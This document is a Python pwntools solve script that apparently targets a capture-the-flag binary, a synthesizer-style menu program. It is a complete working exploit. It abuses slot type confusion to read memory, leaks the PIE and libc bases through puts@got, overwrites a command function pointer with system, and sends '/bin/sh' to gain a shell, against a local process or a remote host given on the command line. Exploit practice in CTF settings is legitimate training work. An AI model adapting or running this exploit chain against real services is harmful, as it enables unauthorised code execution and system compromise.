#!/usr/bin/env python3
from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py              run against ./chall_patched
# python3 solve.py HOST PORT    run against a remote copy

context.binary = exe = ELF("./chall_patched", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

p = conn()
sla = lambda r,d: p.sendlineafter(r, d)
sa  = lambda r,d: p.sendafter(r, d)

def add_filter(label):
    sla(b"> ", b"2")
    sla(b"Cutoff (Hz): ", b"440")
    sla(b"Resonance (0.0-1.0): ", b"0.5")
    sla(b"Mode (1=lowpass 2=highpass 3=bandpass): ", b"1")
    sa(b"Label (up to 32 bytes): ", label.ljust(0x20, b"\x00")[:0x20])

def edit_filter_label(slot, label):
    sla(b"> ", b"6")
    sla(b"): ", str(slot).encode())
    sla(b"New cutoff: ", b"440")
    sla(b"New resonance: ", b"0.5")
    sla(b"New mode: ", b"1")
    sa(b"New label (up to 32 bytes): ", label.ljust(0x20, b"\x00")[:0x20])

def repatch(slot, typ):
    sla(b"> ", b"7")
    sla(b"): ", str(slot).encode())
    sla(b"New type (1=osc 2=filter 3=env 4=lfo): ", str(typ).encode())

def record(slot):
    sla(b"> ", b"9")
    sla(b"): ", str(slot).encode())
    p.recvuntil(b"Recorded samples (hex): ")
    line = p.recvline().strip()
    return bytes.fromhex(line.decode())

def play(slot, data):
    sla(b"> ", b"8")
    sla(b"): ", str(slot).encode())
    sa(b"samples: ", data)

def make_label(bufsize, bufptr):
    # filter label sits at struct offset 0x20; bytes[0x10:0x18]=bufsize, [0x18:0x20]=bufptr
    return b"A" * 0x10 + p64(bufsize) + p64(bufptr)

def main():
    # Stage 1: leak PIE base via "Module info" (prints cmd_preprocessor == &noop_preprocess)
    add_filter(make_label(8, 0))          # slot 0, placeholder
    sla(b"> ", b"11")
    sla(b"): ", b"0")
    p.recvuntil(b"Signal chain processor: ")
    leak = int(p.recvline().strip(), 16)
    base = leak - exe.symbols["noop_preprocess"]
    log.info(f"pie leak = {hex(leak)} base = {hex(base)}")
    assert base & 0xfff == 0, "bad PIE base"

    puts_got = base + exe.got["puts"]
    cmd_pre  = base + exe.symbols["cmd_preprocessor"]

    # Stage 2: arbitrary read -> leak libc from puts@got
    edit_filter_label(0, make_label(8, puts_got))
    repatch(0, 1)                          # filter -> oscillator
    leak_bytes = record(0)
    puts_libc = u64(leak_bytes[:8])
    libc.address = puts_libc - libc.symbols["puts"]
    log.info(f"puts@libc = {hex(puts_libc)} libc base = {hex(libc.address)}")
    assert libc.address & 0xfff == 0, "bad libc base"
    system = libc.symbols["system"]

    # Stage 3: arbitrary write cmd_preprocessor = system
    repatch(0, 2)                          # oscillator -> filter
    edit_filter_label(0, make_label(8, cmd_pre))
    repatch(0, 1)                          # filter -> oscillator
    play(0, p64(system))                   # writes system into cmd_preprocessor

    # Stage 4: every menu line goes through cmd_preprocessor(line) == system(line)
    p.sendlineafter(b"> ", b"/bin/sh")
    p.interactive()

if __name__ == "__main__":
    main()
